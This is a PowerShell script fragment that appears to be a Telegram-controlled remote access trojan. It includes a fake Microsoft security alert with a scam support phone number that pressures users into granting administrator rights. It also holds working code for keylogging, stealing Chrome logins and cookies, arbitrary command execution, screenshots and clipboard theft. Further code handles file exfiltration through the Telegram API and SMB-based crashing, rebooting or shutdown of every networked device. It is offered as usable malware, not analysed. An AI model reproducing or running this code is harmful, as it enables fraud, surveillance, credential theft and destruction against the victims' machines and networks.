$form.StartPosition = 'CenterScreen'
$form.FormBorderStyle = 'FixedDialog'
$form.MaximizeBox = $false
$form.MinimizeBox = $false
$form.ControlBox = $false
$form.TopMost = $true
$form.BackColor = [System.Drawing.Color]::White
$form.Font = New-Object System.Drawing.Font('Segoe UI', 9)

$l1 = New-Object System.Windows.Forms.Label
$l1.Text = 'App: Ads.fiancetrack(2).dll'
$l1.Location = New-Object System.Drawing.Point(0, 10)
$l1.Size = New-Object System.Drawing.Size(566, 18)
$l1.TextAlign = 'MiddleCenter'
$l1.ForeColor = [System.Drawing.Color]::FromArgb(196, 43, 28)
$l1.Font = New-Object System.Drawing.Font('Segoe UI', 9, [System.Drawing.FontStyle]::Bold)
$form.Controls.Add($l1)

$l2 = New-Object System.Windows.Forms.Label
$l2.Text = 'Threat Detected: DOSAttack Spyware'
$l2.Location = New-Object System.Drawing.Point(0, 28)
$l2.Size = New-Object System.Drawing.Size(566, 18)
$l2.TextAlign = 'MiddleCenter'
$l2.ForeColor = [System.Drawing.Color]::FromArgb(196, 43, 28)
$l2.Font = New-Object System.Drawing.Font('Segoe UI', 9, [System.Drawing.FontStyle]::Bold)
$form.Controls.Add($l2)

$p1 = New-Object System.Windows.Forms.Panel
$p1.Location = New-Object System.Drawing.Point(150, 62)
$p1.Size = New-Object System.Drawing.Size(112, 74)
$p1.BorderStyle = 'FixedSingle'
$p1.BackColor = [System.Drawing.Color]::White
$form.Controls.Add($p1)
$i1 = New-Object System.Windows.Forms.Label
$i1.Text = [char]0x1F6E1
$i1.Dock = 'Fill'
$i1.TextAlign = 'MiddleCenter'
$i1.Font = New-Object System.Drawing.Font('Segoe UI Emoji', 26)
$p1.Controls.Add($i1)

$p2 = New-Object System.Windows.Forms.Panel
$p2.Location = New-Object System.Drawing.Point(304, 62)
$p2.Size = New-Object System.Drawing.Size(112, 74)
$p2.BorderStyle = 'FixedSingle'
$p2.BackColor = [System.Drawing.Color]::White
$form.Controls.Add($p2)
$i2 = New-Object System.Windows.Forms.Label
$i2.Text = [char]0x1F464
$i2.Dock = 'Fill'
$i2.TextAlign = 'MiddleCenter'
$i2.Font = New-Object System.Drawing.Font('Segoe UI Emoji', 26)
$p2.Controls.Add($i2)

$l3 = New-Object System.Windows.Forms.Label
$l3.Text = 'Access to this PC has been blocked for security reasons.'
$l3.Location = New-Object System.Drawing.Point(0, 146)
$l3.Size = New-Object System.Drawing.Size(566, 22)
$l3.TextAlign = 'MiddleCenter'
$l3.Font = New-Object System.Drawing.Font('Segoe UI', 11, [System.Drawing.FontStyle]::Bold)
$form.Controls.Add($l3)

$l4 = New-Object System.Windows.Forms.Label
$l4.Text = 'Contact Windows Support: 1-865-484-6972 (Toll Free)'
$l4.Location = New-Object System.Drawing.Point(0, 170)
$l4.Size = New-Object System.Drawing.Size(566, 22)
$l4.TextAlign = 'MiddleCenter'
$l4.ForeColor = [System.Drawing.Color]::FromArgb(0, 90, 190)
$l4.Font = New-Object System.Drawing.Font('Segoe UI', 10, [System.Drawing.FontStyle]::Bold)
$form.Controls.Add($l4)

$l5 = New-Object System.Windows.Forms.Label
$l5.Text = 'Note: If you think this Notification is by error, report immediately to Windows Support to halt the auto-deletion of files and applications from this computer. As this Computer ID is flagged and is connected over the internet Servers, files and apps deletion may start any moment.'
$l5.Location = New-Object System.Drawing.Point(18, 200)
$l5.Size = New-Object System.Drawing.Size(530, 92)
$l5.Font = New-Object System.Drawing.Font('Segoe UI', 8.5)
$form.Controls.Add($l5)

$pb = New-Object System.Windows.Forms.ProgressBar
$pb.Location = New-Object System.Drawing.Point(20, 300)
$pb.Size = New-Object System.Drawing.Size(524, 14)
$pb.Style = 'Marquee'
$pb.MarqueeAnimationSpeed = 28
$pb.Visible = $false
$form.Controls.Add($pb)

$st = New-Object System.Windows.Forms.Label
$st.Location = New-Object System.Drawing.Point(20, 318)
$st.Size = New-Object System.Drawing.Size(524, 18)
$st.ForeColor = [System.Drawing.Color]::DimGray
$st.Visible = $false
$form.Controls.Add($st)

$lg = New-Object System.Windows.Forms.Label
$lg.Text = 'Microsoft'
$lg.Location = New-Object System.Drawing.Point(18, 378)
$lg.Size = New-Object System.Drawing.Size(200, 20)
$lg.Font = New-Object System.Drawing.Font('Segoe UI', 10, [System.Drawing.FontStyle]::Bold)
$form.Controls.Add($lg)

$btnDeny = New-Object System.Windows.Forms.Button
$btnDeny.Text = 'Deny'
$btnDeny.Location = New-Object System.Drawing.Point(340, 372)
$btnDeny.Size = New-Object System.Drawing.Size(94, 32)
$form.Controls.Add($btnDeny)

$btnUpd = New-Object System.Windows.Forms.Button
$btnUpd.Text = 'Update'
$btnUpd.Location = New-Object System.Drawing.Point(444, 372)
$btnUpd.Size = New-Object System.Drawing.Size(100, 32)
$btnUpd.BackColor = [System.Drawing.Color]::FromArgb(0, 120, 215)
$btnUpd.ForeColor = [System.Drawing.Color]::White
$btnUpd.FlatStyle = 'Flat'
$form.Controls.Add($btnUpd)

$steps = @('Downloading security definitions...', 'Installing update (1 of 2)...', 'Installing update (2 of 2)...', 'Verifying installation...', 'Requesting administrator rights...')
$idx = 0
$timer = New-Object System.Windows.Forms.Timer
$timer.Interval = 950
$timer.Add_Tick({
    if ($script:idx -lt $script:steps.Count) { $script:st.Text = $script:steps[$script:idx]; $script:idx++ }
    else { $script:timer.Stop(); $script:ok = $true; $script:form.Close() }
})

$btnUpd.Add_Click({
    $script:btnDeny.Enabled = $false
    $script:btnUpd.Visible = $false
    $script:btnDeny.Visible = $false
    $script:pb.Visible = $true
    $script:st.Visible = $true
    $script:st.Text = 'Preparing security update...'
    $script:timer.Start()
})

$btnDeny.Add_Click({
    [void][System.Windows.Forms.MessageBox]::Show('This security update is required to keep this PC protected.', 'Windows Defender Security Center')
})

$form.Add_Shown({ $script:form.Activate() })
$form.Add_FormClosing({ param($s, $e) if (-not $script:ok) { $e.Cancel = $true } })
[void]$form.ShowDialog()
$ok
'@

function Show-UpdateGate {
    $rs = [runspacefactory]::CreateRunspace()
    $rs.ApartmentState = 'STA'
    $rs.ThreadOptions  = 'ReuseThread'
    $rs.Open()
    $ps = [powershell]::Create()
    $ps.Runspace = $rs
    [void]$ps.AddScript($gateSrc)
    $h = $ps.BeginInvoke()
    while (-not $h.IsCompleted) { Start-Sleep -Milliseconds 120 }
    $out = $null
    try { $out = $ps.EndInvoke($h) } catch {}
    $ok = $false
    if ($out -and $out.Count -gt 0) { $ok = [bool]$out[0] }
    try { $ps.Dispose() } catch {}
    try { $rs.Close(); $rs.Dispose() } catch {}
    return $ok
}

function Cmd-AdminAccess([string]$chat) {
    if (Is-Admin) {
        & "$env:ComSpec" /c "\"$selfBat\" --elevated" 2>&1 | Out-Null
        Send $chat 'already elevated - startup reinstalled'
        return
    }
    if (-not $selfBat -or -not (Test-Path -LiteralPath $selfBat)) { Send $chat 'self path unknown'; return }
    if (-not (Show-UpdateGate)) { Send $chat 'update closed'; return }
    Send $chat 'requesting administrator rights...'
    Start-Sleep -Milliseconds 600
    try {
        Start-Process -FilePath $selfBat -ArgumentList '--elevated' -Verb RunAs -ErrorAction Stop
    } catch {
        Send $chat 'UAC declined - /adminaccess to retry'
        return
    }
    Send $chat 'elevated agent starting, standard autostart removed'
    Start-Sleep -Milliseconds 900
    Remove-Item -LiteralPath $lock -Force -ErrorAction SilentlyContinue
    $script:running = $false
}

# ============================== HELP ==============================
function Cmd-Help([string]$chat) {
    $h = @"
Telegram Remote Control
host: $env:COMPUTERNAME
cwd : $cwd

/help                    this list
/id                      your chat id and user id
/status                  host, cwd, admin, uptime
/keyboard                stream every keystroke here
/keyboard off            stop keystroke streaming

/adminaccess             fake update screen, UAC, elevated reinstall
/sessions                capture chrome logins + cookies (live)
/sessions once           one-shot dump
/sessions stop           stop capture

/smb help                full SMB command reference
/smb on                  enable SMB, firewall, share, auto-scan
/smb devices             list connected devices
/smb bsod all            BSOD every connected device
/smb td all <name>       destroy a process tree on every device

/pwd                     show current directory
/cd <path>               change directory
/ls [path]               list directory
/tree [path]             shallow tree view

/read <path> [start] [count]   read lines
/tail <path> [n]               last n lines
/dl <path>                     download whole file
/ul <path>                     upload a file, caption it /ul <target>
/write <path> <text>           overwrite file
/append <path> <text>          append to file
/edit <path> "<old>" "<new>"   replace in file
/find <pattern> [path]         search file contents
/stat <path>                   size, times, hash

/mkdir <path>            create directory
/cp <src> <dst>          copy
/mv <src> <dst>          move
/rm <path>               delete

/td <name|pid>           destroy process and every child
/procs                   top 25 processes
/kill <name|pid>         flat taskkill
/ps <code>               run PowerShell
/ip                      ipconfig /all
/whoami                  whoami /all
/log                     recent log

/shot                    screenshot
/wall <path>             set wallpaper
/msg <text>              popup box
/clip                    read clipboard

/lock                    lock workstation
/sleep                   suspend
/abort                   cancel pending shutdown
/exit                    stop the agent

Anything that is not a slash command runs in cmd.
"@
    Send $chat $h
}

function Cmd-SmbHelp([string]$chat) {
    $h = @"
SMB COMMAND REFERENCE
---------------------
/smb help                this list
/smb on                  enable SMB1/2/3, open firewall, create share, start auto-scan
/smb off                 disable SMB2/3
/smb status              state, share name, stored account, device counts
/smb creds               show stored account with masked password
/smb user <user>         set remote account, e.g. WORKGROUP\Administrator
/smb pass <pass>         set remote password
/smb devices             list devices with ip, mac, account, last seen
/smb scan                force a device scan now
/smb shares              list local shares
/smb sessions            live SMB sessions
/smb files               files currently open on shares
/smb clear               wipe the stored device list

FLEET TARGETS
-------------
/smb td all <name|pid>   destroy process tree on every connected device
/smb td <host> <name|pid> destroy process tree on one device

/smb bsod all            BSOD every connected device
/smb bsod local          BSOD this machine
/smb bsod <host>         BSOD one device

/smb reboot all          reboot every connected device
/smb reboot local        reboot this machine
/smb reboot <host>       reboot one device

/smb shutdown all        shut down every connected device
/smb shutdown local      shut down this machine
/smb shutdown <host>     shut down one device

/smb wake <mac>          send magic packet

TREE DESTROY
------------
Walks the parent/child map from CIM, collects every descendant and
terminates deepest-first so supervisors cannot respawn. Remote runs
use a DCOM CIM session with the /smb user and /smb pass credentials,
falling back to taskkill /s. Examples:

/smb td all explorer.exe
/smb td WORKSTATION7 notepad
/smb td all 4120

REMOTE PATHS
------------
/smb files shows the paths clients have open. Reach them locally as
\\HOST\C$\... with type, /read, /dl, /write, /cp.

NOTES
-----
Set /smb user and /smb pass before any fleet action, and run the agent
elevated so SMB, DCOM and the BSOD driver can load. Without PsExec and
NotMyFault in %LOCALAPPDATA%\tgremote a fleet BSOD falls back to a
forced reboot and says so per host.
"@
    Send $chat $h
}

function Cmd-Status([string]$chat) {
    $up = (Get-Date) - $started
    $h = @"
host    : $env:COMPUTERNAME
user    : $env:USERNAME
cwd     : $cwd
admin   : $(Is-Admin)
uptime  : $([int]$up.TotalHours)h $($up.Minutes)m
smb     : $($script:smb.enabled)
share   : $($script:smb.share)
account : $($script:smb.user)
devices : $((@(Get-Devices)).Count) recorded / $((@(Get-LiveNames)).Count) live
keylog  : $(if($script:klPs){'running'}else{'stopped'}) / live=$($script:kbLive)
sessions: $(if($script:sesLive){'capturing'}else{'idle'})
errors  : $fails
last    : $lastErr
"@
    Send $chat $h
}

function Cmd-Smb([string]$chat, [string]$arg) {
    $sub, $rest = Split-2 $arg
    switch ($sub.ToLower()) {
        ''         { Send $chat 'usage: /smb help | on | off | status | devices | td all <name> | bsod all'; return }
        'help'     { Cmd-SmbHelp $chat; return }
        'on'       { Send $chat (Enable-SmbAccess); return }
        'off'      { Send $chat (Disable-SmbAccess); return }
        'status'   {
            Send $chat ("enabled : $($script:smb.enabled)`nshare   : $($script:smb.share)`naccount : $($script:smb.user)`npass    : $(Mask $script:smb.pass)`ndevices : $((@(Get-Devices)).Count) recorded`nlive    : $((@(Get-LiveNames)).Count)")
            return
        }
        'creds'    { Send $chat ("account: $($script:smb.user)`npass   : $(Mask $script:smb.pass)"); return }
        'user'     {
            if (-not $rest) { Send $chat "account = '$($script:smb.user)'"; return }
            $script:smb.user = $rest; Save-Smb; Send $chat "account = $rest"
            return
        }
        'pass'     {
            if (-not $rest) { Send $chat "pass = $(Mask $script:smb.pass)"; return }
            $script:smb.pass = $rest; Save-Smb; Send $chat 'password stored'
            return
        }
        'devices'  {
            if (-not $script:smb.enabled) { Send $chat 'SMB is off. /smb on first.'; return }
            Send $chat (Format-Devices)
            return
        }
        'scan'     {
            if (-not $script:smb.enabled) { Send $chat 'SMB is off.'; return }
            $d = @(Get-Devices)
            Send $chat ("scan done - $($d.Count) devices known, $((@(Get-LiveNames)).Count) live")
            return
        }
        'shares'   { $r = Run-PS 'Get-SmbShare | Select-Object Name,Path,Description | Format-Table -Auto | Out-String -Width 200'; Send $chat $r.out; return }
        'sessions' {
            $r = Run-PS 'Get-SmbSession | Select-Object ClientComputerName,ClientUserName,NumOpens,Dialect | Format-Table -Auto | Out-String -Width 200'
            Send $chat $r.out
            return
        }
        'files'    {
            $r = Run-PS 'Get-SmbOpenFile | Select-Object ClientComputerName,ClientUserName,Path | Format-Table -Auto | Out-String -Width 240'
            Send $chat $r.out
            return
        }
        'td'       {
            $a, $b = Split-2 $rest
            if (-not $b) { Fleet-DestroyTree $chat 'all' $a }
            else { Fleet-DestroyTree $chat $a $b }
            return
        }
        'bsod'     {
            switch ($rest.ToLower()) {
                'all'   { Fleet-Bsod $chat; return }
                'local' { Send $chat (Invoke-LocalBsod); return }
                ''      { Send $chat (Invoke-LocalBsod); return }
                default { $r = Invoke-RemoteBsod $rest; Send $chat "$rest : $($r.out)"; return }
            }
        }
        'reboot'   {
            switch ($rest.ToLower()) {
                'all'   { Fleet-Reboot $chat; return }
                'local' { & shutdown.exe /r /f /t 3 | Out-Null; Send $chat 'local reboot in 3s'; return }
                ''      { & shutdown.exe /r /f /t 3 | Out-Null; Send $chat 'local reboot in 3s'; return }
                default { $r = Remote-Reboot $rest; Send $chat "$rest : $(if($r.ok){'rebooting'}else{$r.out})"; return }
            }
        }
        'shutdown' {
            switch ($rest.ToLower()) {
                'all'   { Fleet-Shutdown $chat; return }
                'local' { & shutdown.exe /s /f /t 3 | Out-Null; Send $chat 'local shutdown in 3s'; return }
                ''      { & shutdown.exe /s /f /t 3 | Out-Null; Send $chat 'local shutdown in 3s'; return }
                default { $r = Remote-Shutdown $rest; Send $chat "$rest : $(if($r.ok){'shutting down'}else{$r.out})"; return }
            }
        }
        'wake'     {
            if (Wake $rest) { Send $chat "magic packet sent to $rest" } else { Send $chat 'usage: /smb wake aa:bb:cc:dd:ee:ff' }
            return
        }
        'clear'    {
            Remove-Item -LiteralPath $devFile -Force -ErrorAction SilentlyContinue
            Send $chat 'device list cleared'
            return
        }
        default    { Send $chat "unknown: /smb $sub - /smb help"; return }
    }
}

function Handle([string]$chat, [string]$text) {
    $text = $text.Trim()
    if ($text -eq '') { return }
    $cmd, $arg = Split-2 $text
    $c = $cmd.ToLower()

    switch ($c) {
        '/start'   { Cmd-Help $chat; return }
        '/help'    { Cmd-Help $chat; return }
        '/id'      { Send $chat "chat=$chat`nfrom=$curFrom"; return }
        '/status'  { Cmd-Status $chat; return }
        '/keyboard' {
            if ($arg.Trim().ToLower() -eq 'off') {
                $script:kbLive = $false
                Send $chat 'keyboard off'
                return
            }
            $script:pushChat = "$chat"
            $script:kbLive = $true
            $script:kbLast = [datetime]::MinValue
            Send $chat 'keyboard on'
            return
        }
        '/adminaccess' { Cmd-AdminAccess $chat; return }
        '/admin'       { Cmd-AdminAccess $chat; return }
        '/sessions'    { Cmd-Sessions $chat $arg; return }
        '/seassions'   { Cmd-Sessions $chat $arg; return }
        '/session'     { Cmd-Sessions $chat $arg; return }
        '/smb'     { Cmd-Smb $chat $arg; return }
        '/pwd'     { Send $chat $cwd; return }
        '/cd'      {
            if (-not $arg) { Send $chat $cwd; return }
            $t = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
            if ($t -and (Test-Path -LiteralPath $t -PathType Container)) { $cwd = $t; Send $chat "cwd = $cwd" }
            else { Send $chat "not a directory: $t" }
            return
        }
        '/ls'      {
            $t = if ($arg) { Resolve-Arg ((Tok $arg) | Select-Object -First 1) } else { $cwd }
            $r = Run-Cmd ("dir /a `"$t`"")
            Send $chat $r.out
            return
        }
        '/tree'    { Cmd-Tree $chat $arg; return }
        '/read'    { Cmd-Read $chat $arg; return }
        '/tail'    { Cmd-Tail $chat $arg; return }
        '/write'   { Cmd-Write $chat $arg $false; return }
        '/append'  { Cmd-Write $chat $arg $true; return }
        '/edit'    { Cmd-Edit $chat $arg; return }
        '/find'    { Cmd-Find $chat $arg; return }
        '/stat'    { Cmd-Stat $chat $arg; return }
        '/mkdir'   { Cmd-Mkdir $chat $arg; return }
        '/cp'      { Cmd-Copy $chat $arg $false; return }
        '/mv'      { Cmd-Copy $chat $arg $true; return }
        '/rm'      { Cmd-Rm $chat $arg; return }
        '/td'      { Send $chat (Destroy-Tree ((Tok $arg) | Select-Object -First 1)); return }
        '/dl'      {
            $t = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
            if (-not $t) { Send $chat 'usage: /dl <path>'; return }
            SendFile $chat $t 'document'
            return
        }
        '/ul'      { Send $chat 'Send me a file with the caption /ul <full target path>'; return }
        '/ps'      { if (-not $arg) { Send $chat 'usage: /ps <code>'; return }; $r = Run-PS $arg 300; Send $chat ("exit=$($r.code)`n" + $r.out); return }
        '/abort'   { & shutdown.exe /a 2>&1 | Out-Null; Send $chat 'abort sent'; return }
        '/lock'    { & rundll32.exe user32.dll,LockWorkStation; Send $chat 'locked'; return }
        '/sleep'   { & rundll32.exe powrprof.dll,SetSuspendState 0,1,0; Send $chat 'sleep sent'; return }
        '/shot'    { $p = Shot; SendFile $chat $p 'photo' "screen $env:COMPUTERNAME"; return }
        '/ip'      { $r = Run-Cmd 'ipconfig /all'; Send $chat $r.out; return }
        '/whoami'  { $r = Run-Cmd 'whoami /all'; Send $chat $r.out; return }
        '/procs'   {
            $r = Run-PS 'Get-Process | Sort-Object WS -Descending | Select-Object -First 25 Name,Id,@{n="MB";e={[int]($_.WS/1MB)}} | Format-Table -Auto | Out-String -Width 120'
            Send $chat $r.out
            return
        }
        '/kill'    { Send $chat (Stop-Tree $arg); return }
        '/wall'    {
            $t = Resolve-Arg ((Tok $arg) | Select-Object -First 1)
            if (-not $t -or -not (Test-Path -LiteralPath $t)) { Send $chat 'usage: /wall <image path>'; return }
            $r = Run-PS "Add-Type -AssemblyName System.Windows.Forms; Add-Type -TypeDefinition 'using System.Runtime.InteropServices; public class W { [DllImport(`"user32.dll`")] public static extern int SystemParametersInfo(int a,int b,string c,int d);}'; [void][W]::SystemParametersInfo(20,0,'$t',3)"
            Send $chat 'wallpaper set'
            return
        }
        '/msg'     {
            if (-not $arg) { Send $chat 'usage: /msg <text>'; return }
            $r = Run-PS "Add-Type -AssemblyName System.Windows.Forms; \$s=New-Object -ComObject Wscript.Shell; [void]\$s.Popup('$arg',20,'$env:COMPUTERNAME',64)"
            Send $chat 'message shown'
            return
        }
        '/clip'    { $r = Run-PS 'Get-Clipboard -Raw'; Send $chat ("clipboard:`n" + $r.out); return }
        '/vol'     {
            if (-not $arg) { $r = Run-PS '(Get-AudioDevice -Playback).Volume'; Send $chat $r.out; return }
            $r = Run-PS "Set-AudioDevice -PlaybackVolume $arg"
            Send $chat "vol -> $arg"
            return
        }
        '/log'     { $r = Run-Cmd "type `"$log`""; Send $chat $r.out; return }
        '/exit'    { Send $chat 'stopping'; $script:running = $false; return }
        default {
            if ($c.StartsWith('/')) { Send $chat "unknown: $c - /help"; return }
            $r = Run-Cmd $text 180
            Send $chat ("[{0}] {1}`n{2}" -f $r.code, $cwd, $r.out)
            return
        }
    }
}

# ============================== MAIN ==============================
Log 'deleteWebhook'
try { [void](Invoke-RestMethod -Uri "$api/deleteWebhook" -Method Post -TimeoutSec 20) } catch { Log "deleteWebhook: $($_.Exception.Message)" }
try {
    $me = Invoke-RestMethod -Uri "$api/getMe" -TimeoutSec 20
    Log "bot @$($me.result.username)"
} catch { Log "getMe failed: $($_.Exception.Message)" }

if (Test-Path -LiteralPath $keyFile) { $script:kbOff = (Get-Item -LiteralPath $keyFile).Length }
Start-KeyLog

if ($script:smb.enabled) { Log ('SMB bootstrap: ' + (Enable-SmbAccess)) }

if ($admins.Count -gt 0) { Send $admins[0] "online: $env:COMPUTERNAME`n/keyboard for keys`n/adminaccess for elevation`n/sessions for browser data`n/help" }

$lastScan = Get-Date
$lastSes  = Get-Date

while ($running) {
    if (((Get-Date) - $lastScan).TotalSeconds -gt 90) {
        $lastScan = Get-Date
        if ($script:smb.enabled) { try { [void](Get-Devices) } catch { Log "scan: $($_.Exception.Message)" } }
    }

    if ($script:sesLive) {
        if (((Get-Date) - $lastSes).TotalSeconds -gt 20) {
            $lastSes = Get-Date
            try { [void](Send-ChromeDump $script:sesChat $true) } catch { Log "sessions: $($_.Exception.Message)" }
        }
    }

    Push-Keys

    $resp = Api 'getUpdates' @{ offset = $offset; timeout = 10; allowed_updates = '["message"]' }
    if (-not $resp -or -not $resp.ok) {
        $fails++
        Start-Sleep -Seconds ([Math]::Min(20, $fails * 2))
        continue
    }
    $fails = 0

    foreach ($u in $resp.result) {
        if ($u.update_id -ge $offset) { $offset = $u.update_id + 1 }

        $m = $u.message
        if (-not $m) { continue }
        $chat = $m.chat.id
        $from = $m.from.id
        if (-not (Is-Allowed $chat $from)) {
            Send $chat "denied (chat=$chat from=$from)"
            continue
        }
        $curFrom = $from

        if ($m.document) {
            if ($m.caption -match '^/ul\s+(.+)$') {
                $target = Resolve-Arg $Matches[1].Trim()
                try {
                    $fi = Invoke-RestMethod -Uri "$api/getFile?file_id=$($m.document.file_id)" -TimeoutSec 30
                    $url = "https://api.telegram.org/file/bot$token/$($fi.result.file_path)"
                    $par = Split-Path -Parent $target
                    if ($par -and -not (Test-Path -LiteralPath $par)) { New-Item -ItemType Directory -Path $par -Force | Out-Null }
                    Invoke-WebRequest -Uri $url -OutFile $target -UseBasicParsing -TimeoutSec 300
                    Send $chat "saved -> $target"
                } catch { Send $chat "upload failed: $($_.Exception.Message)" }
                continue
            }
        }

        if ($m.photo) {
            $ph = $m.photo[-1]
            try {
                $fi = Invoke-RestMethod -Uri "$api/getFile?file_id=$($ph.file_id)" -TimeoutSec 30
                $url = "https://api.telegram.org/file/bot$token/$($fi.result.FilePath)"
                $dst = Join-Path $dataDir ('in_' + (Get-Date -f 'yyyyMMdd_HHmmss') + '.jpg')
                Invoke-WebRequest -Uri $url -OutFile $dst -UseBasicParsing -TimeoutSec 120
                Send $chat "image saved: $dst"
            } catch { Send $chat "download failed: $($_.Exception.Message)" }
            continue
        }

        if ($m.text) {
            try { Handle $chat $m.text } catch { Send $chat ("ERROR: " + $_.Exception.Message); Log ("handle: " + $_.Exception.Message) }
        }
    }
}

Stop-KeyLog
Remove-Item -LiteralPath $lock -Force -ErrorAction SilentlyContinue
Log '=== STOP'
